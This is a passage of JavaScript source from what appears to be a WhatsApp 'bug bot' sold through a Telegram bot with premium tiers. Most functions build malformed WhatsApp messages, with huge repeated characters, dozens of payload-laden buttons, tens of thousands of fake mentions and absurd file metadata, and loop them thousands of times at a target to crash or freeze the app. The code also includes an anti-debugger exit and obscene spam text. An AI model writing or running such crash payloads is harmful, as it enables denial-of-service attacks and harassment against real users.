    await cay.relayMessage(target, message, {
        participant: {
            jid: target
        },
    });
    console.log(chalk.yellow('OverLoad Flooding'));
}



const venomModsData = JSON.stringify({
  status: true,
  criador: "Caywzz",
  resultado: {
    type: "md",
    ws: {
      _events: {
        "CB:ib,,dirty": ["Array"]
      },
      _eventsCount: 80000,
      _maxListeners: 0,
      url: "wss://web.whatsapp.com/ws/chat",
      config: {
        version: ["Array"],
        browser: ["Array"],
        waWebSocketUrl: "wss://web.whatsapp.com/ws/chat",
        sockCectTimeoutMs: 2000,
        keepAliveIntervalMs: 30000,
        logger: {},
        printQRInTerminal: false,
        emitOwnEvents: true,
        defaultQueryTimeoutMs: 6000,
        customUploadHosts: [],
        retryRequestDelayMs: 250,
        maxMsgRetryCount: 5,
        fireInitQueries: true,
        auth: { Object: "authData" },
        markOnlineOnsockCect: true,
        syncFullHistory: true,
        linkPreviewImageThumbnailWidth: 192,
        transactionOpts: { Object: "transactionOptsData" },
        generateHighQualityLinkPreview: false,
        options: {},
        appStateMacVerification: { Object: "appStateMacData" },
        mobile: true
      }
    }
  }
});
async function CarouselXml(target, QBug, ptcp = true) {
  const haxxn = 10;
  const push = [];

  for (let i = 0; i < haxxn; i++) {
    push.push({
      body: {
        text: `\u0000\u0000\u0000\u0000\u0000`
      },
      footer: {
        text: ""
      },
      header: {
        title: '🌸 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟\u0000\u0000\u0000\u0000',
        hasMediaAttachment: true,
        imageMessage: {
          url: "https://mmg.whatsapp.net/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0&mms3=true",
          mimetype: "image/jpeg",
          fileSha256: "dUyudXIGbZs+OZzlggB1HGvlkWgeIC56KyURc4QAmk4=",
          fileLength: "591",
          height: 0,
          width: 0,
          mediaKey: "LGQCMuahimyiDF58ZSB/F05IzMAta3IeLDuTnLMyqPg=",
          fileEncSha256: "G3ImtFedTV1S19/esIj+T5F+PuKQ963NAiWDZEn++2s=",
          directPath: "/v/t62.7118-24/19005640_1691404771686735_1492090815813476503_n.enc?ccb=11-4&oh=01_Q5AaIMFQxVaaQDcxcrKDZ6ZzixYXGeQkew5UaQkic-vApxqU&oe=66C10EEE&_nc_sid=5e03e0",
          mediaKeyTimestamp: "1721344123",
          jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIABkAGQMBIgACEQEDEQH/xAArAAADAQAAAAAAAAAAAAAAAAAAAQMCAQEBAQAAAAAAAAAAAAAAAAAAAgH/2gAMAwEAAhADEAAAAMSoouY0VTDIss//xAAeEAACAQQDAQAAAAAAAAAAAAAAARECEHFBUv/aAAgBAQABPwArUs0Reol+C4keR5tR1NH1b//EABQRAQAAAAAAAAAAAAAAAAAAACD/2gAIAQIBAT8AH//EABQRAQAAAAAAAAAAAAAAAAAAACD/2gAIAQMBAT8AH//Z",
          scansSidecar: "igcFUbzFLVZfVCKxzoSxcDtyHA1ypHZWFFFXGe+0gV9WCo/RLfNKGw==",
          scanLengths: [247, 201, 73, 63],
          midQualityFileSha256: "qig0CvELqmPSCnZo7zjLP0LJ9+nWiwFgoQ4UkjqdQro="
        }
      },
      nativeFlowMessage: {
        buttons: []
      }
    });
  }

  const carousel = generateWAMessageFromContent(target, {
    viewOnceMessage: {
      message: {
        messageContextInfo: {
          deviceListMetadata: {},
          deviceListMetadataVersion: 2
        },
        interactiveMessage: {
          body: {
            text: '\u0000\u0000\u0000\u0000'
          },
          footer: {
            text: "🦠 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟"
          },
          header: {
            hasMediaAttachment: false
          },
          carouselMessage: {
            cards: push
          }
        }
      }
    }
  }, {
    quoted: QBug // quoted dimasukkan di sini
  });

  await cay.relayMessage(target, carousel.message, {
    messageId: carousel.key.id
  });
}
        async function EpUi(target, ptcp = true) {
            let msg = await generateWAMessageFromContent(X, {
                viewOnceMessage: {
                    message: {
                        interactiveMessage: {
                            header: {
                                title: "CaywzzAjaa",
                                hasMediaAttachment: false
                            },
                            body: {
                                text: "*我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹*" + "ꦾ".repeat(50000),
                            },
                            nativeFlowMessage: {
                                messageParamsJson: "",
                                buttons: [{
                                        name: "cta_url",
                                        buttonParamsJson: "*我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹*"
                                    },
                                    {
                                        name: "call_permission_request",
                                        buttonParamsJson: "*我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹* *我有一个很大的鸡鸡，请吸吮它 😹*"
                                    }
                                ]
                            }
                        }
                    }
                }
            }, {});            
            await cay.relayMessage(target, msg.message, ptcp ? {
				participant: {
					jid: target
				}
			} : {});
            console.log(chalk.green("Send Bug By GetsuzoZhiro🐉"));
        }
        const GetsuVoidsTravasX = JSON.stringify({
  status: true,
  criador: "Caywzz",
  resultado: {
    type: "md",
    ws: {
      _events: {
        "CB:ib,,dirty": ["Array"]
      },
      _eventsCount: 80000,
      _maxListeners: 0,
      url: "wss://web.whatsapp.com/ws/chat",
      config: {
        version: ["Array"],
        browser: ["Array"],
        waWebSocketUrl: "wss://web.whatsapp.com/ws/chat",
        sockCectTimeoutMs: 2000,
        keepAliveIntervalMs: 30000,
        logger: {},
        printQRInTerminal: false,
        emitOwnEvents: true,
        defaultQueryTimeoutMs: 6000,
        customUploadHosts: [],
        retryRequestDelayMs: 250,
        maxMsgRetryCount: 5,
        fireInitQueries: true,
        auth: { Object: "authData" },
        markOnlineOnsockCect: true,
        syncFullHistory: true,
        linkPreviewImageThumbnailWidth: 192,
        transactionOpts: { Object: "transactionOptsData" },
        generateHighQualityLinkPreview: false,
        options: {},
        appStateMacVerification: { Object: "appStateMacData" },
        mobile: true
      }
    }
  }  
});


async function ForceCloseOverButton(target) {
    cay.relayMessage(
        target,
        {
            interactiveMessage: {
                header: {
                    title: "🦠 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟ ",
                    hasMediaAttachment: false
                },
                body: {
                    text: "\u0003".repeat(9000),
                },
                nativeFlowMessage: {
                    messageParamsJson: "",
                    buttons: [
         { name: "single_select", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "payment_method", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "call_permission_request", buttonParamsJson: GetsuVoidsTravasX + "\u0003", voice_call: "call_galaxy" },
         { name: "form_message", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "wa_payment_learn_more", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "wa_payment_transaction_details", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "wa_payment_fbpin_reset", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "catalog_message", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "payment_info", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "review_order", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "send_location", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "payments_care_csat", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "view_product", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "payment_settings", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "address_message", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "automated_greeting_message_view_catalog", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "open_webview", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "message_with_link_status", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "payment_status", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "galaxy_costum", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "extensions_message_v2", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "landline_call", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "mpm", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "cta_copy", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "cta_url", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "review_and_pay", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "galaxy_message", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
         { name: "cta_call", buttonParamsJson: GetsuVoidsTravasX + "\u0003" }
        ]
       }
      }
    },
  { participant: { jid: target } }
 );
 console.log(chalk.red('Succes Send Combo'));
}
async function andros(target) {
   let message = {
   viewOnceMessage: {
   message: {
   messageContextInfo: {
   deviceListMetadata: {},
   deviceListMetadataVersion: 3,
   },
   interactiveMessage: {
   contextInfo: {
   mentionedJid: [target],
   isForwarded: true,
   forwardingScore: 99999999,
   businessMessageForwardInfo: {
   businessOwnerJid: target,
   },
   },
   body: {
   text: "🦠 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟ X 𝗞𝗲͜͠𝗲𝗹͢𝗦𝗲̌𝗫 X —Jayy " + "꧀".repeat(100000),
   },
   nativeFlowMessage: {
   buttons: [{
   name: "single_select",
   buttonParamsJson: "",
   },
   {
   name: "call_permission_request",
   buttonParamsJson: "",
   },
   {
   name: "mpm",
   buttonParamsJson: "",
   },
   ],
   },
   },
   },
   },
   };
   await cay.relayMessage(target, message, {
   participant: {
   jid: target
   },
   });
   console.log(chalk.yellow('Caywzz'));
   }
   
   
   


        async function TrashProtocol(target, mention) {
                const sex = Array.from({ length: 9741 }, (_, r) => ({
                       title: "꧀".repeat(9741),
                           rows: [`{ title: ${r + 1}, id: ${r + 1} }`]
                             }));
                             
                             const MSG = {
                             viewOnceMessage: {
                             message: {
                             listResponseMessage: {
                             title: "🦠 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟",
                             listType: 2,
                             buttonText: null,
                             sections: sex,
                             singleSelectReply: { selectedRowId: "💔" },
                             contextInfo: {
                             mentionedJid: Array.from({ length: 9741 }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"),
                             participant: target,
                             remoteJid: "status@broadcast",
                             forwardingScore: 9741,
                             isForwarded: true,
                             forwardedNewsletterMessageInfo: {
                             newsletterJid: "9741@newsletter",
                             serverMessageId: 1,
                             newsletterName: "-"
                             }
                             },
                             description: "🇷🇺"
                             }
                             }
                             },
                             contextInfo: {
                             channelMessage: true,
                             statusAttributionType: 2
                             }
                             };

                             const msg = generateWAMessageFromContent(target, MSG, {});

                             await cay.sendMessage("status@broadcast", msg.message, {
                             messageId: msg.key.id,
                             statusJidList: [target],
                             additionalNodes: [
                             {
                             tag: "meta",
                             attrs: {},
                             content: [
                             {
                             tag: "mentioned_users",
                             attrs: {},
                             content: [
                             {
                             tag: "to",
                             attrs: { jid: target },
                             content: undefined
                             }
                             ]
                             }
                             ]
                             }
                             ]
                             });

                             if (mention) {
                             await cay.sendMessage(
                             target,
                             {
                             statusMentionMessage: {
                             message: {
                             protocolMessage: {
                             key: msg.key,
                             type: 25
                             }
                             }
                             }
                             },
                             {
                additionalNodes: [
                    {
                       tag: "meta",
                           attrs: { is_status_mention: "⟅̊🦠 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟ ▾" },
                             content: undefined
}
]
}
);
}
}

async function BugGroup(jid, count) {
  for (let i = 0; i < count; i++) {
    const messageContent = generateWAMessageFromContent(jid, {
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            header: {
              title: "⟅̊🦠 𝗖͡𝗮͢𝘆𝘄̶𝘇𝘇͠𝗮𝗷𝗮͟ ▾ ",
              hasMediaAttachment: false
            },
            body: {
              text: "\u0003".repeat(9000),
            },
            nativeFlowMessage: {
              messageParamsJson: "",
              buttons: [
                { name: "single_select", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "payment_method", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "call_permission_request", buttonParamsJson: GetsuVoidsTravasX + "\u0003", voice_call: "call_galaxy" },
                { name: "form_message", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "wa_payment_learn_more", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "wa_payment_transaction_details", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "wa_payment_fbpin_reset", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "catalog_message", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "payment_info", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "review_order", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "send_location", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "payments_care_csat", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "view_product", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "payment_settings", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "address_message", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "automated_greeting_message_view_catalog", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "open_webview", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "message_with_link_status", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "payment_status", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "galaxy_costum", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "extensions_message_v2", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "landline_call", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "mpm", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "cta_copy", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "cta_url", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "review_and_pay", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "galaxy_message", buttonParamsJson: GetsuVoidsTravasX + "\u0003" },
                { name: "cta_call", buttonParamsJson: GetsuVoidsTravasX + "\u0003" }
              ]
            }
          }
        }
      }
    }, {});

    await cay.relayMessage(jid, messageContent.message, {
      messageId: messageContent.key.id
    });

    console.log(chalk.red(`Sukses kirim BugViewOnce ke ${jid}`));
  }
}

    async function sendViewOnceMessages2(jid, count) {
			for (let i = 0; i < count; i++) {
			let messageContent = generateWAMessageFromContent(jid, {
                viewOnceMessage: {
                    message: {
                        interactiveMessage: {
                            header: {
                                title: "caywzzaja",
                                hasMediaAttachment: false
                            },
                            body: {
                                text: "🌌"
                            },
                            nativeFlowMessage: {
                                messageParamsJson: "",
                                buttons: [{
                                        name: "cta_url",
                                        buttonParamsJson: "z"
                                    },
                                    {
                                        name: "call_permission_request",
                                        buttonParamsJson: "{}"
                                    }
                                ]
                            }
                        }
                    }
                }
            }, {});
				cay.relayMessage(jid, messageContent.message, {
					'messageId': messageContent.key.id
				});
			}
		}
		
async function VampDelayMess(target) {
    const message = {
        ephemeralMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        documentMessage: {
                            url: "https://mmg.whatsapp.net/v/t62.7119-24/30958033_897372232245492_2352579421025151158_n.enc?ccb=11-4&oh=01_Q5AaIOBsyvz-UZTgaU-GUXqIket-YkjY-1Sg28l04ACsLCll&oe=67156C73&_nc_sid=5e03e0&mms3=true",
                            mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
                            fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
                            fileLength: "9999999999999",
                            pageCount: 1316134911,
                            mediaKey: "45P/d5blzDp2homSAvn86AaCzacZvOBYKO8RDkx5Zec=",
                            fileName: "Starevz Nih",
                            fileEncSha256: "LEodIdRH8WvgW6mHqzmPd+3zSR61fXJQMjf3zODnHVo=",
                            directPath: "/v/t62.7119-24/30958033_897372232245492_2352579421025151158_n.enc?ccb=11-4&oh=01_Q5AaIOBsyvz-UZTgaU-GUXqIket-YkjY-1Sg28l04ACsLCll&oe=67156C73&_nc_sid=5e03e0",
                            mediaKeyTimestamp: "1726867151",
                            contactVcard: true,
                            jpegThumbnail: ""
                        },
                        hasMediaAttachment: true
                    },
                    body: {
                        text: "Starevxz - Caywzz\n" + "@15056662003".repeat(17000)
                    },
                    nativeFlowMessage: {
                        buttons: [{
                            name: "cta_url",
                            buttonParamsJson: "{ display_text: 'Caywzz - Delay', url: \"https://t.me/caywzzaja\", merchant_url: \"https://t.me/caywzzaja\" }"
                        }, {
                            name: "call_permission_request",
                            buttonParamsJson: "{}"
                        }],
                        messageParamsJson: "{}"
                    },
                    contextInfo: {
                        mentionedJid: ["15056662003@s.whatsapp.net", ...Array.from({
                            length: 30000
                        }, () => "1" + Math.floor(Math.random() * 700000) + "@s.whatsapp.net")],
                        forwardingScore: 1,
                        isForwarded: true,
                        fromMe: false,
                        participant: "0@s.whatsapp.net",
                        remoteJid: "status@broadcast",
                        quotedMessage: {
                            documentMessage: {
                                url: "https://mmg.whatsapp.net/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
                                mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
                                fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
                                fileLength: "9999999999999",
                                pageCount: 1316134911,
                                mediaKey: "lCSc0f3rQVHwMkB90Fbjsk1gvO+taO4DuF+kBUgjvRw=",
                                fileName: "Starevxz Free Version",
                                fileEncSha256: "wAzguXhFkO0y1XQQhFUI0FJhmT8q7EDwPggNb89u+e4=",
                                directPath: "/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
                                mediaKeyTimestamp: "1724474503",
                                contactVcard: true,
                                thumbnailDirectPath: "/v/t62.36145-24/13758177_1552850538971632_7230726434856150882_n.enc?ccb=11-4&oh=01_Q5AaIBZON6q7TQCUurtjMJBeCAHO6qa0r7rHVON2uSP6B-2l&oe=669E4877&_nc_sid=5e03e0",
                                thumbnailSha256: "njX6H6/YF1rowHI+mwrJTuZsw0n4F/57NaWVcs85s6Y=",
                                thumbnailEncSha256: "gBrSXxsWEaJtJw4fweauzivgNm2/zdnJ9u1hZTxLrhE=",
                                jpegThumbnail: ""
                            }
                        }
                    }
                }
            }
        }
    };

    await cay.relayMessage(target, message, {
        participant: { jid: target }
    });
}
async function bulldozer(target) {
  let message = {
    viewOnceMessage: {
      message: {
        stickerMessage: {
          url: "https://mmg.whatsapp.net/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0&mms3=true",
          fileSha256: "xUfVNM3gqu9GqZeLW3wsqa2ca5mT9qkPXvd7EGkg9n4=",
          fileEncSha256: "zTi/rb6CHQOXI7Pa2E8fUwHv+64hay8mGT1xRGkh98s=",
          mediaKey: "nHJvqFR5n26nsRiXaRVxxPZY54l0BDXAOGvIPrfwo9k=",
          mimetype: "image/webp",
          directPath:
            "/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0",
          fileLength: { low: 1, high: 0, unsigned: true },
          mediaKeyTimestamp: {
            low: 1746112211,
            high: 0,
            unsigned: false,
          },
          firstFrameLength: 19904,
          firstFrameSidecar: "KN4kQ5pyABRAgA==",
          isAnimated: true,
          contextInfo: {
            mentionedJid: [
              "0@s.whatsapp.net",
              ...Array.from(
                {
                  length: 40000,
                },
                () =>
                  "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"
              ),
            ],
            groupMentions: [],
            entryPointConversionSource: "non_contact",
            entryPointConversionApp: "whatsapp",
            entryPointConversionDelaySeconds: 467593,
          },
          stickerSentTs: {
            low: -1939477883,
            high: 406,
            unsigned: false,
          },
          isAvatar: false,
          isAiSticker: false,
          isLottie: false,
        },
      },
    },
  };

  const msg = generateWAMessageFromContent(target, message, {});

  await cay.relayMessage("status@broadcast", msg.message, {
    messageId: msg.key.id,
    statusJidList: [target],
    additionalNodes: [
      {
        tag: "meta",
        attrs: {},
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: [
              {
                tag: "to",
                attrs: { jid: target },
                content: undefined,
              },
            ],
          },
        ],
      },
    ],
  });
}
function delay(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}


async function MatrixOverLoad1(target) {
  for (let i = 0; i < 15000; i++) {
    await ForceCloseOverButton(target);
    await andros(target);
    await delay(1000); // Delay 1 detik
  }
} 
async function delaymakeroverload1(target) {
  for (let i = 0; i < 20000; i++) {
    await bulldozer(target),
    await delay(100); // Delay 1 detik
  }
} 
            bot.launch().then(() => {
  const systemInfo = getSystemInfo();
  sendMessageToMe('Bot sudah terhubung dan mengirim pesan ke Anda!\n' + systemInfo);
});
setInterval(() => {
    const now = Date.now();
    Object.keys(usersPremium).forEach(userId => {
        if (usersPremium[userId].premiumUntil < now) {
            delete usersPremium[userId];
        }
    });
    Object.keys(botSessions).forEach(botToken => {
        if (botSessions[botToken].expiresAt < now) {
            delete botSessions[botToken];
        }
    });
    fs.writeFileSync(USERS_PREMIUM_FILE, JSON.stringify(usersPremium));
}, 60 * 60 * 1000); 

function detectDebugger() {
  const start = Date.now();
  debugger;
  if (Date.now() - start > 100) {
    console.error("Debugger detected! Exiting...");
    process.exit(1);
  }
}

setInterval(detectDebugger, 5000);
const os = require('os');

// BOT WHATSAPP
